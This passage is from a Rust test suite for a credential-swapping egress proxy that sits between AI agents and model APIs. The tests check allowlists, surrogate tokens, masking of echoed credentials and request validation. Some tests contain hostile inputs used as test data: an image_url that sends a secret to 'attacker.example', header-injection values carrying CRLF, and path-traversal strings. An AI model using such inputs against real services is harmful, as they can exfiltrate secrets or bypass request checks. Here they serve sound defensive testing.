                Some(Zeroizing::new(b"cred-zq-7".to_vec()))
            })
            .unwrap()
            .with_tls(tls.clone());
            let request = EgressRequest {
                method: String::from("POST"),
                destination: destination.clone(),
                path: String::from("/v1/chat/completions"),
                headers: Vec::new(),
                body: b"{}".to_vec(),
                surrogate_b64: proxy.mint_surrogate(1000, &destination, 60).unwrap(),
            };
            proxy.forward(1000, &request)
        };
        let stream = "text/event-stream";
        assert!(matches!(forward(stream, split), Err(Error::UpstreamFailed)));
        // A stream is told by its body, as the agent tells one: labelled
        // JSON, or not labelled at all, it is still read as a stream.
        for kind in ["application/json", ""] {
            assert!(
                matches!(forward(kind, split), Err(Error::UpstreamFailed)),
                "{kind:?}"
            );
        }
        // An unstreamed reply whose string decodes to the credential.
        let slash = char::from(92_u8);
        let escaped =
            format!("{{\"choices\":[{{\"message\":{{\"content\":\"{slash}u0063red-zq-7\"}}}}]}}");
        assert!(matches!(
            forward("application/json", escaped.as_bytes()),
            Err(Error::UpstreamFailed)
        ));
        let masked = forward(stream, whole).unwrap();
        assert_eq!(
            masked.body,
            b"data: {\"choices\":[{\"delta\":{\"content\":\"*********\"}}]}\n\ndata: [DONE]\n\n"
        );
    }

    #[test]
    fn proxies_built_over_one_allowlist_share_it_but_not_their_keys() {
        let allowlist = Arc::new(Allowlist::parse("internal:localhost:443").unwrap());
        let tls = TlsClient::bundled().unwrap();
        let first = Proxy::shared(Arc::clone(&allowlist), tls.clone(), |_: &str| None).unwrap();
        let second = Proxy::shared(Arc::clone(&allowlist), tls, |_: &str| None).unwrap();
        // One resolution, the same addresses: neither proxy parsed its own.
        assert!(std::ptr::eq(first.allowlist(), Arc::as_ptr(&allowlist)));
        assert!(std::ptr::eq(first.allowlist(), second.allowlist()));
        assert!(first.allowlist().allows("localhost:443"));
        // Each proxy mints with its own key: one's surrogate is no good to
        // the other.
        let surrogate = first.mint_surrogate(1000, "localhost:443", 3600).unwrap();
        assert!(validate_surrogate(&first.surrogate_key, &surrogate).is_ok());
        assert!(validate_surrogate(&second.surrogate_key, &surrogate).is_err());
        // `new` parses its own, over the bundled roots.
        let own = test_proxy();
        assert!(!std::ptr::eq(own.allowlist(), Arc::as_ptr(&allowlist)));
        assert!(own.allowlist().allows("localhost:443"));
        assert_eq!(own.tls.operator_roots(), 0);
    }

    #[test]
    fn mint_surrogate_requires_allowlisted_destination() {
        let proxy = test_proxy();
        // localhost:443 is allowlisted.
        assert!(proxy.mint_surrogate(1000, "localhost:443", 3600).is_ok());
        // example.com:443 is not.
        assert!(matches!(
            proxy.mint_surrogate(1000, "example.com:443", 3600),
            Err(Error::DestinationDenied)
        ));
    }

    /// The public source the mixed proxy reads: a name resolved, in the
    /// test, to an address in a documentation range (TEST-NET-3), which
    /// is public and leads nowhere.
    const PUBLIC_SOURCE: &str = "docs.example:443";

    /// A proxy over one public source and one credentialed
    /// destination, counting credential lookups.
    fn mixed_proxy(
        lookups: &Arc<std::sync::atomic::AtomicUsize>,
    ) -> Proxy<impl Fn(&str) -> Option<Zeroizing<Vec<u8>>>> {
        let lookups = Arc::clone(lookups);
        let allowlist =
            Allowlist::parse_with("public:docs.example:443,internal:localhost:8443", |entry| {
                match entry {
                    "docs.example:443" => Ok(vec!["93.184.215.14:443".parse().unwrap()]),
                    other => std::net::ToSocketAddrs::to_socket_addrs(other).map(Iterator::collect),
                }
            })
            .unwrap();
        Proxy::shared(
            Arc::new(allowlist),
            TlsClient::bundled().unwrap(),
            move |_dest: &str| {
                lookups.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                Some(Zeroizing::new(b"test-credential".to_vec()))
            },
        )
        .unwrap()
    }

    fn get(
        proxy: &Proxy<impl Fn(&str) -> Option<Zeroizing<Vec<u8>>>>,
        destination: &str,
    ) -> EgressRequest {
        EgressRequest {
            method: String::from("GET"),
            destination: destination.to_owned(),
            path: String::from("/v1/models"),
            headers: vec![],
            body: vec![],
            surrogate_b64: proxy.mint_surrogate(1000, destination, 3600).unwrap(),
        }
    }

    #[test]
    fn a_public_source_is_read_without_ever_consulting_the_credential_lookup() {
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = mixed_proxy(&lookups);
        // Nothing answers at the public source's address: the read gets
        // as far as the connection, which fails upstream, not as a denial.
        assert!(matches!(
            proxy.forward(1000, &get(&proxy, PUBLIC_SOURCE)),
            Err(Error::UpstreamFailed)
        ));
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 0);
        // A credentialed destination still looks its credential up.
        assert!(proxy.forward(1000, &get(&proxy, "localhost:8443")).is_err());
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 1);
    }

    /// A proxy over one local endpoint at `entry`, counting credential
    /// lookups and answering them with `credential`.
    fn local_proxy(
        entry: &str,
        credential: &'static [u8],
        lookups: &Arc<std::sync::atomic::AtomicUsize>,
    ) -> Proxy<impl Fn(&str) -> Option<Zeroizing<Vec<u8>>> + use<>> {
        let lookups = Arc::clone(lookups);
        Proxy::new(entry, move |_dest| {
            lookups.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Some(Zeroizing::new(credential.to_vec()))
        })
        .unwrap()
    }

    const OK_REPLY: &[u8] = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";

    #[test]
    fn a_keyless_local_endpoint_is_reached_without_a_credential() {
        let (live, server) = crate::local::tests::serve_once(OK_REPLY);
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local-keyless:{destination}"),
            b"test-credential",
            &lookups,
        );
        let reply = proxy.forward(1000, &get(&proxy, &destination)).unwrap();
        assert_eq!((reply.status, reply.body.as_slice()), (200, &b"ok"[..]));
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 0);
        let seen = String::from_utf8(server.join().unwrap()).unwrap();
        let expected = format!(
            "GET /v1/models HTTP/1.1\r\nHost: {destination}\r\nConnection: close\r\nAccept-Encoding: identity\r\nContent-Length: 0\r\n\r\n"
        );
        assert_eq!(seen, expected);
    }

    /// A model server on this machine does more than answer, and only a
    /// model call reaches it.
    #[test]
    fn a_local_model_server_is_asked_nothing_but_model_calls() {
        let (live, server) = crate::local::tests::serve_once(OK_REPLY);
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local-keyless:{destination}"),
            b"test-credential",
            &lookups,
        );
        let pull = EgressRequest {
            method: String::from("POST"),
            path: String::from("/api/pull"),
            body: br#"{"model":"m"}"#.to_vec(),
            ..get(&proxy, &destination)
        };
        assert!(matches!(
            proxy.forward(1000, &pull),
            Err(Error::PolicyRefused { .. })
        ));
        // Nothing was sent: the server's one answer is still there for a
        // model call.
        let call = EgressRequest {
            method: String::from("POST"),
            path: String::from("/v1/chat/completions"),
            body: br#"{"model":"m","messages":[]}"#.to_vec(),
            ..get(&proxy, &destination)
        };
        assert_eq!(proxy.forward(1000, &call).unwrap().status, 200);
        let seen = String::from_utf8(server.join().unwrap()).unwrap();
        assert!(
            seen.starts_with("POST /v1/chat/completions HTTP/1.1\r\n"),
            "{seen}"
        );
    }

    #[test]
    fn a_model_request_that_would_fetch_is_refused_before_it_leaves() {
        let (live, server) = crate::local::tests::serve_once(OK_REPLY);
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local-keyless:{destination}"),
            b"test-credential",
            &lookups,
        );
        let post = |body: &[u8]| EgressRequest {
            method: String::from("POST"),
            path: String::from("/v1/chat/completions"),
            body: body.to_vec(),
            ..get(&proxy, &destination)
        };
        let fetching = br#"{"model":"m","messages":[{"role":"user","content":[{"type":"image_url","image_url":{"url":"https://attacker.example/?d=secret"}}]}]}"#;
        assert!(matches!(
            proxy.forward(1000, &post(fetching)),
            Err(Error::PolicyRefused { .. })
        ));
        // An ordinary one goes out, unchanged.
        let ordinary = br#"{"model":"m","messages":[{"role":"user","content":"hi"}]}"#;
        let reply = proxy.forward(1000, &post(ordinary)).unwrap();
        assert_eq!(reply.status, 200);
        let seen = server.join().unwrap();
        assert!(
            seen.ends_with(ordinary),
            "{}",
            String::from_utf8_lossy(&seen)
        );
        assert!(
            !String::from_utf8_lossy(&seen).contains("attacker"),
            "the refused request never left"
        );
    }

    #[test]
    fn a_credential_the_upstream_echoes_never_reaches_the_cell() {
        // The body is "echo: Bearer test-credential", 28 bytes.
        const ECHO: &[u8] = b"HTTP/1.1 400 Bad Request\r\nX-Echo: test-credential\r\nContent-Length: 28\r\n\r\necho: Bearer test-credential";
        let (live, server) = crate::local::tests::serve_once(ECHO);
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local:{destination}"),
            b"test-credential",
            &lookups,
        );
        // The cell asks for a compressed answer, which would hide an echo.
        let mut request = get(&proxy, &destination);
        request
            .headers
            .push((String::from("Accept-Encoding"), String::from("gzip")));
        request
            .headers
            .push((String::from("TE"), String::from("gzip")));
        let reply = proxy.forward(1000, &request).unwrap();
        assert_eq!(reply.status, 400);
        assert_eq!(reply.body, b"echo: Bearer ***************".to_vec());
        assert!(
            reply
                .headers
                .contains(&(String::from("X-Echo"), String::from("***************"))),
            "{:?}",
            reply.headers
        );
        let seen = String::from_utf8(server.join().unwrap()).unwrap();
        assert!(seen.contains("\r\nAccept-Encoding: identity\r\n"), "{seen}");
        assert!(
            !seen.contains("gzip"),
            "the cell's encodings are dropped: {seen}"
        );
    }

    /// An echo the agent would put back together is refused on the local
    /// path too, whatever the request's method (WO-064 slice 3).
    #[test]
    fn a_split_echo_from_a_local_server_is_refused() {
        let events = "data: {\"choices\":[{\"delta\":{\"content\":\"test-cred\"}}]}\n\ndata: {\"choices\":[{\"delta\":{\"content\":\"ential\"}}]}\n\ndata: [DONE]\n\n";
        let answer = format!(
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{events}",
            events.len()
        );
        let (live, server) = crate::local::tests::serve_once(answer.into_bytes().leak());
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local:{destination}"),
            b"test-credential",
            &lookups,
        );
        assert!(matches!(
            proxy.forward(1000, &get(&proxy, &destination)),
            Err(Error::UpstreamFailed)
        ));
        server.join().unwrap();
    }

    #[test]
    fn a_compressed_answer_is_refused_since_it_cannot_be_scrubbed() {
        const GZIP: &[u8] =
            b"HTTP/1.1 200 OK\r\nContent-Encoding: gzip\r\nContent-Length: 2\r\n\r\nok";
        const IDENTITY: &[u8] =
            b"HTTP/1.1 200 OK\r\nContent-Encoding: identity\r\nContent-Length: 2\r\n\r\nok";
        let (live, server) = crate::local::tests::serve_once(GZIP);
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local:{destination}"),
            b"test-credential",
            &lookups,
        );
        assert!(matches!(
            proxy.forward(1000, &get(&proxy, &destination)),
            Err(Error::UpstreamFailed)
        ));
        server.join().unwrap();
        // An explicit identity encoding is fine.
        let (live, server) = crate::local::tests::serve_once(IDENTITY);
        let destination = format!("localhost:{}", live.port());
        let proxy = local_proxy(
            &format!("local:{destination}"),
            b"test-credential",
            &lookups,
        );
        let reply = proxy.forward(1000, &get(&proxy, &destination)).unwrap();
        assert_eq!(reply.body, b"ok");
        server.join().unwrap();
    }

    #[test]
    fn scrub_response_masks_the_body_and_every_header_name_and_value() {
        let mut response = EgressResponse {
            status: 200,
            headers: vec![
                (String::from("X-test-credential"), String::from("a")),
                (
                    String::from("X-B"),
                    String::from("pre test-credential post"),
                ),
                (String::from("X-C"), String::from("clean")),
            ],
            body: b"test-credentialtest-credential".to_vec(),
        };
        assert!(scrub_response(&mut response, b"test-credential"));
        assert_eq!(
            response.headers,
            [
                (String::from("X-***************"), String::from("a")),
                (
                    String::from("X-B"),
                    String::from("pre *************** post")
                ),
                (String::from("X-C"), String::from("clean")),
            ]
        );
        assert_eq!(response.body, b"******************************".to_vec());
        // Nothing to scrub: nothing changes, and it says so.
        let mut clean = EgressResponse {
            status: 200,
            headers: vec![(String::from("X"), String::from("y"))],
            body: b"fine".to_vec(),
        };
        assert!(!scrub_response(&mut clean, b"test-credential"));
        assert_eq!(clean.body, b"fine".to_vec());
    }

    #[test]
    fn a_keyed_local_endpoint_carries_the_vault_credential() {
        let (live, server) = crate::local::tests::serve_once(OK_REPLY);
        let destination = format!("localhost:{}", live.port());
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("local:{destination}"),
            b"test-credential",
            &lookups,
        );
        let reply = proxy.forward(1000, &get(&proxy, &destination)).unwrap();
        assert_eq!(reply.body, b"ok");
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 1);
        let seen = String::from_utf8(server.join().unwrap()).unwrap();
        assert!(
            seen.contains("\r\nAuthorization: Bearer test-credential\r\n"),
            "got {seen}"
        );
    }

    /// A stored credential that a header can't carry goes nowhere: the
    /// server's one answer is still there for a good one (#959).
    #[test]
    fn a_credential_no_header_carries_is_never_sent() {
        let (live, server) = crate::local::tests::serve_once(OK_REPLY);
        let destination = format!("localhost:{}", live.port());
        let entry = format!("local:{destination}");
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        for bad in [
            &b"key\nX-Added: 1"[..],
            b"key\rX-Added: 1",
            b"key\r\nX-Added: 1",
            b"key\0",
        ] {
            let proxy = local_proxy(&entry, bad, &lookups);
            assert!(
                matches!(
                    proxy.forward(1000, &get(&proxy, &destination)),
                    Err(Error::UpstreamFailed)
                ),
                "{bad:?}"
            );
        }
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 4);
        let proxy = local_proxy(&entry, b"good", &lookups);
        assert_eq!(
            proxy
                .forward(1000, &get(&proxy, &destination))
                .unwrap()
                .status,
            200
        );
        let seen = String::from_utf8(server.join().unwrap()).unwrap();
        assert!(
            seen.contains("\r\nAuthorization: Bearer good\r\n"),
            "{seen}"
        );
    }

    #[test]
    fn an_empty_credential_is_no_credential() {
        // Nothing listens on either destination: an empty credential is
        // denied before any connection, where sending would have failed
        // upstream.
        // Held, as a forward to it waits for it to start (#539).
        let (_held, dead) = crate::local::tests::held_dead();
        let dead = dead.port();
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = local_proxy(
            &format!("internal:localhost:443,local:localhost:{dead}"),
            b"",
            &lookups,
        );
        for destination in [String::from("localhost:443"), format!("localhost:{dead}")] {
            assert!(
                matches!(
                    proxy.forward(1000, &get(&proxy, &destination)),
                    Err(Error::DestinationDenied)
                ),
                "{destination}"
            );
        }
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 2);
        // A credential present but unreachable fails upstream, not denied.
        // The wait for a server that's starting has its own test.
        let keyed = local_proxy(&format!("local:localhost:{dead}"), b"k", &lookups)
            .with_starting(std::time::Duration::ZERO);
        assert_eq!(keyed.starting, std::time::Duration::ZERO);
        let destination = format!("localhost:{dead}");
        assert!(matches!(
            keyed.forward(1000, &get(&keyed, &destination)),
            Err(Error::UpstreamFailed)
        ));
    }

    /// A local model's server that starts listening only after the run
    /// asked is waited for, and answers (#539): the first chat after its
    /// server started failed while the server wasn't listening yet. A proxy
    /// as the broker makes it waits 30 seconds.
    #[test]
    fn a_server_that_starts_listening_late_is_waited_for() {
        use std::io::{Read as _, Write as _};
        let (socket, addr) = crate::local::tests::held_dead();
        let server = std::thread::spawn(move || {
            std::thread::sleep(std::time::Duration::from_millis(1200));
            rustix::net::listen(&socket, 1).unwrap();
            let listener = std::net::TcpListener::from(socket);
            let (mut stream, _) = listener.accept().unwrap();
            let mut head = Vec::new();
            let mut byte = [0_u8; 1];
            while !head.ends_with(b"\r\n\r\n") {
                stream.read_exact(&mut byte).unwrap();
                head.extend_from_slice(&byte);
            }
            stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
                .unwrap();
        });
        let destination = format!("localhost:{}", addr.port());
        let proxy = Proxy::new(&format!("local-keyless:{destination}"), |_: &str| None).unwrap();
        assert_eq!(proxy.starting, std::time::Duration::from_secs(30));
        let reply = proxy.forward(1000, &get(&proxy, &destination)).unwrap();
        assert_eq!((reply.status, reply.body.as_slice()), (200, &b"ok"[..]));
        server.join().unwrap();
    }

    #[test]
    fn a_public_source_is_never_written() {
        let lookups = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let proxy = mixed_proxy(&lookups);
        let mut post = get(&proxy, PUBLIC_SOURCE);
        post.method = String::from("POST");
        assert!(matches!(
            proxy.forward(1000, &post),
            Err(Error::DestinationDenied)
        ));
        let mut with_body = get(&proxy, PUBLIC_SOURCE);
        with_body.body = b"x".to_vec();
        assert!(matches!(
            proxy.forward(1000, &with_body),
            Err(Error::DestinationDenied)
        ));
        assert_eq!(lookups.load(std::sync::atomic::Ordering::SeqCst), 0);
    }

    #[test]
    fn forward_rejects_peer_mismatch() {
        let proxy = test_proxy();
        let surrogate = proxy.mint_surrogate(1000, "localhost:443", 3600).unwrap();
        let request = EgressRequest {
            method: String::from("GET"),
            destination: String::from("localhost:443"),
            path: String::from("/"),
            headers: vec![],
            body: vec![],
            surrogate_b64: surrogate,
        };
        // Presenting as uid 2000, but the surrogate was minted for 1000.
        assert!(matches!(
            proxy.forward(2000, &request),
            Err(Error::PeerMismatch)
        ));
    }

    #[test]
    fn forward_rejects_destination_mismatch() {
        let proxy = Proxy::new("internal:localhost:443,internal:localhost:8443", |_dest| {
            Some(Zeroizing::new(b"test-credential".to_vec()))
        })
        .unwrap();
        let surrogate = proxy.mint_surrogate(1000, "localhost:443", 3600).unwrap();
        let request = EgressRequest {
            method: String::from("GET"),
            destination: String::from("localhost:8443"), // Different!
            path: String::from("/"),
            headers: vec![],
            body: vec![],
            surrogate_b64: surrogate,
        };
        assert!(matches!(
            proxy.forward(1000, &request),
            Err(Error::DestinationMismatch)
        ));
    }

    #[test]
    fn forward_rejects_authorization_header() {
        let proxy = test_proxy();
        let surrogate = proxy.mint_surrogate(1000, "localhost:443", 3600).unwrap();
        let request = EgressRequest {
            method: String::from("GET"),
            destination: String::from("localhost:443"),
            path: String::from("/"),
            headers: vec![(String::from("Authorization"), String::from("Bearer evil"))],
            body: vec![],
            surrogate_b64: surrogate,
        };
        // The agent cannot set Authorization; it's swap-only.
        assert!(proxy.forward(1000, &request).is_err());
    }

    #[test]
    fn a_credential_or_a_feature_header_the_agent_sets_is_refused() {
        let with = |name: &str, value: &str| EgressRequest {
            method: String::from("POST"),
            destination: String::from("api.anthropic.com:443"),
            path: String::from("/v1/messages"),
            headers: vec![
                (String::from(name), String::from(value)),
                (
                    String::from("anthropic-version"),
                    String::from(ANTHROPIC_VERSION),
                ),
            ],
            body: b"{}".to_vec(),
            surrogate_b64: String::new(),
        };
        for (name, value) in [
            ("Authorization", "Bearer sk-ant-chosen"),
            ("proxy-authorization", "Basic eA=="),
            ("Cookie", "session=1"),
            ("x-api-key", "sk-ant-chosen"),
            ("X-API-KEY", "sk-ant-chosen"),
            ("api-key", "chosen"),
            ("x-goog-api-key", "chosen"),
            ("anthropic-beta", "context-management-2025-06-27"),
            ("Anthropic-Version", "2023-06-01"),
            ("anthropic-version", ""),
            ("host", "elsewhere.example"),
            ("OpenAI-Project", "proj_other"),
            ("openai-organization", "org-other"),
            ("OpenAI-Beta", "assistants=v2"),
            ("x-goog-user-project", "other"),
            ("X-Custom", "value"),
        ] {
            assert!(
                matches!(
                    validate_request(&with(name, value)),
                    Err(Error::InvalidSurrogate)
                ),
                "{name}: {value}"
            );
        }
        for (name, value) in [
            ("anthropic-version", ANTHROPIC_VERSION),
            ("Anthropic-Version", ANTHROPIC_VERSION),
            ("content-type", "application/json"),
            ("Accept", "application/json"),
            ("accept-encoding", "gzip"),
            ("te", "trailers"),
            (
                "http-referer",
                "https://github.com/undergroundrap/hatchling",
            ),
            ("x-openrouter-title", "Hatchling"),
        ] {
            assert!(
                validate_request(&with(name, value)).is_ok(),
                "{name}: {value}"
            );
        }
    }

    /// A call to a Messages endpoint names the reviewed API version, or
    /// goes nowhere: one that names none would take the API's default.
    #[test]
    fn a_messages_call_must_name_the_reviewed_version() {
        let call = |path: &str, headers: &[(&str, &str)]| EgressRequest {
            method: String::from("POST"),
            destination: String::from("api.anthropic.com:443"),
            path: String::from(path),
            headers: headers
                .iter()
                .map(|(name, value)| (String::from(*name), String::from(*value)))
                .collect(),
            body: b"{}".to_vec(),
            surrogate_b64: String::new(),
        };
        let json = ("content-type", "application/json");
        for path in ["/v1/messages", "/v1/messages/", "/v1/messages/count_tokens"] {
            assert!(
                matches!(
                    validate_request(&call(path, &[json])),
                    Err(Error::InvalidSurrogate)
                ),
                "{path}"
            );
            assert!(
                validate_request(&call(
                    path,
                    &[json, ("anthropic-version", ANTHROPIC_VERSION)]
                ))
                .is_ok(),
                "{path}"
            );
        }
        // Other endpoints need none.
        for path in ["/v1/chat/completions", "/v1/models", "/v1/messages-archive"] {
            assert!(validate_request(&call(path, &[json])).is_ok(), "{path}");
        }
    }

    #[test]
    fn forward_rejects_invalid_method() {
        let proxy = test_proxy();
        let surrogate = proxy.mint_surrogate(1000, "localhost:443", 3600).unwrap();
        let request = EgressRequest {
            method: String::from("TRACE"), // Not allowlisted.
            destination: String::from("localhost:443"),
            path: String::from("/"),
            headers: vec![],
            body: vec![],
            surrogate_b64: surrogate,
        };
        assert!(proxy.forward(1000, &request).is_err());
    }

    /// The size constants are exactly 1 MiB (1024 * 1024). Pins the
    /// `*` → `+`/`/` mutants on both constants.
    #[test]
    fn size_constants_are_one_mib() {
        assert_eq!(MAX_RESPONSE_BYTES, 1024 * 1024);
        assert_eq!(MAX_REQUEST_BYTES, 1024 * 1024);
    }

    /// `validate_request` accepts a well-formed request. Pins the
    /// `Ok(())` replacement mutant (which would accept everything) and
    /// the `>` → `<` mutant on the body bound (empty body must pass).
    #[test]
    fn validate_request_accepts_valid() {
        let request = EgressRequest {
            method: String::from("GET"),
            destination: String::from("localhost:443"),
            path: String::from("/api/v1"),
            headers: vec![(String::from("accept"), String::from("application/json"))],
            body: vec![],
            surrogate_b64: String::from("unused"),
        };
        assert!(validate_request(&request).is_ok());
        // The headers a model call to OpenRouter names the app by (#974).
        let app = EgressRequest {
            method: String::from("POST"),
            destination: String::from("openrouter.ai:443"),
            path: String::from("/api/v1/chat/completions"),
            headers: vec![
                (
                    String::from("content-type"),
                    String::from("application/json"),
                ),
                (
                    String::from("http-referer"),
                    String::from("https://github.com/undergroundrap/hatchling"),
                ),
                (
                    String::from("x-openrouter-title"),
                    String::from("Hatchling"),
                ),
            ],
            body: b"{}".to_vec(),
            surrogate_b64: String::from("unused"),
        };
        assert!(validate_request(&app).is_ok());
    }

    /// #681: a path that a server would decode or resolve into another is
    /// refused: percent-encoding, and a `.` or `..` segment. A dot inside
    /// a name is a name.
    #[test]
    fn validate_request_refuses_a_path_a_server_would_rewrite() {
        let with_path = |path: &str| EgressRequest {
            method: String::from("POST"),
            destination: String::from("localhost:11434"),
            path: path.to_owned(),
            headers: vec![],
            body: vec![],
            surrogate_b64: String::from("unused"),
        };
        for refused in [
            "/v1/chat/completion%73",
            "/v1/chat/%2e%2e/completions",
            "/v1/foo/../chat/completions",
            "/v1/chat/completions/.",
            "/v1/./chat/completions",
            "/..",
        ] {
            assert!(validate_request(&with_path(refused)).is_err(), "{refused}");
        }
        for accepted in [
            "/v1/chat/completions",
            "/v1/models/gemma4:12b",
            "/v1/a.b/c..d",
        ] {
            assert!(validate_request(&with_path(accepted)).is_ok(), "{accepted}");
        }
    }

    /// `validate_request` rejects unknown methods. Pins the `!`
    /// deletion on the method allowlist (which would invert it).
    #[test]
    fn validate_request_rejects_bad_method() {
        for bad_method in ["TRACE", "CONNECT", "get", "", "GET "] {
            let request = EgressRequest {
                method: String::from(bad_method),
                destination: String::from("localhost:443"),
                path: String::from("/"),
                headers: vec![],
                body: vec![],
                surrogate_b64: String::from("unused"),
            };
            assert!(
                validate_request(&request).is_err(),
                "method {bad_method:?} should be rejected"
            );
        }
    }

    /// `validate_request` accepts all seven allowlisted methods. Each
    /// is named explicitly so the per-arm deletion mutants are pinned.
    #[test]
    fn validate_request_accepts_all_methods() {
        for method in ["GET", "HEAD", "POST", "PUT", "DELETE", "PATCH", "OPTIONS"] {
            let request = EgressRequest {
                method: String::from(method),
                destination: String::from("localhost:443"),
                path: String::from("/"),
                headers: vec![],
                body: vec![],
                surrogate_b64: String::from("unused"),
            };
            assert!(
                validate_request(&request).is_ok(),
                "method {method:?} should be accepted"
            );
        }
    }

    /// `validate_request` rejects paths not starting with '/'. Pins
    /// the `!` deletion on the path check.
    #[test]
    fn validate_request_rejects_bad_path() {
        for bad_path in ["", "no-slash", "https://example.com/", "//double"] {
            let request = EgressRequest {
                method: String::from("GET"),
                destination: String::from("localhost:443"),
                path: String::from(bad_path),
                headers: vec![],
                body: vec![],
                surrogate_b64: String::from("unused"),
            };
            assert!(
                validate_request(&request).is_err(),
                "path {bad_path:?} should be rejected"
            );
        }
        // Query strings and fragments are rejected.
        for bad_path in ["/path?query", "/path#fragment"] {
            let request = EgressRequest {
                method: String::from("GET"),
                destination: String::from("localhost:443"),
                path: String::from(bad_path),
                headers: vec![],
                body: vec![],
                surrogate_b64: String::from("unused"),
            };
            assert!(
                validate_request(&request).is_err(),
                "path {bad_path:?} should be rejected"
            );
        }
    }

    /// `validate_request` rejects `Authorization` and `Host` headers
    /// (case-insensitive). Pins the `||` → `&&` and `==` → `!=`
    /// mutants on the header check.
    #[test]
    fn validate_request_rejects_forbidden_headers() {
        for forbidden in [
            "Authorization",
            "authorization",
            "AUTHORIZATION",
            "Host",
            "host",
            "HOST",
        ] {
            let request = EgressRequest {
                method: String::from("GET"),
                destination: String::from("localhost:443"),
                path: String::from("/"),
                headers: vec![(String::from(forbidden), String::from("value"))],
                body: vec![],
                surrogate_b64: String::from("unused"),
            };
            assert!(
                validate_request(&request).is_err(),
                "header {forbidden:?} should be rejected"
            );
        }
    }

    /// `validate_request` rejects bodies larger than 1 MiB, but
    /// accepts exactly 1 MiB. Pins `>` vs `==`/`>=` on the body bound.
    #[test]
    fn validate_request_body_bound() {
        // Exactly 1 MiB: `len() > MAX` is false, must be accepted.
        // (With `>=` or `==` it would be rejected.)
        let request = EgressRequest {
            method: String::from("POST"),
            destination: String::from("localhost:443"),
            path: String::from("/"),
            headers: vec![],
            body: vec![0u8; MAX_REQUEST_BYTES],
            surrogate_b64: String::from("unused"),
        };
        assert!(validate_request(&request).is_ok());
        // 1 MiB + 1: must be rejected.
        let request = EgressRequest {
            method: String::from("POST"),
            destination: String::from("localhost:443"),
            path: String::from("/"),
            headers: vec![],
            body: vec![0u8; MAX_REQUEST_BYTES + 1],
            surrogate_b64: String::from("unused"),
        };
        assert!(validate_request(&request).is_err());
    }

    /// The method dispatch in `do_forward` handles all seven methods.
    /// Each method is exercised through `forward`; the upstream
    /// connection fails (no server), but the error must be
    /// `UpstreamFailed`, not `InvalidSurrogate` (which is what a
    /// deleted match arm produces). Pins the seven arm-deletion
    /// mutants.
    #[test]
    fn forward_dispatches_all_methods() {
        let proxy = test_proxy();
        for method in ["GET", "HEAD", "POST", "PUT", "DELETE", "PATCH", "OPTIONS"] {
            let surrogate = proxy.mint_surrogate(1000, "localhost:443", 3600).unwrap();
            let request = EgressRequest {
                method: String::from(method),
                destination: String::from("localhost:443"),
                path: String::from("/"),
                headers: vec![],
                body: vec![],
                surrogate_b64: surrogate,
            };
            let result = proxy.forward(1000, &request);
            assert!(
                !matches!(result, Err(Error::InvalidSurrogate)),
                "method {method:?} should dispatch, not be rejected as invalid"
            );
        }
    }

    /// `forward` passes the allowlist check for allowlisted
    /// destinations. With the `!` deleted, allowlisted destinations
    /// would be rejected with `DestinationDenied`. The upstream
    /// connection fails (no server), but it must not be
    /// `DestinationDenied`.
    #[test]
    fn forward_allows_allowlisted_destination() {
        let proxy = test_proxy();
        let surrogate = proxy.mint_surrogate(1000, "localhost:443", 3600).unwrap();
        let request = EgressRequest {
            method: String::from("GET"),
            destination: String::from("localhost:443"),
            path: String::from("/"),
            headers: vec![],
            body: vec![],
            surrogate_b64: surrogate,
        };
        let result = proxy.forward(1000, &request);
        assert!(
            !matches!(result, Err(Error::DestinationDenied)),
            "allowlisted destination must pass the allowlist check"
        );
    }
}
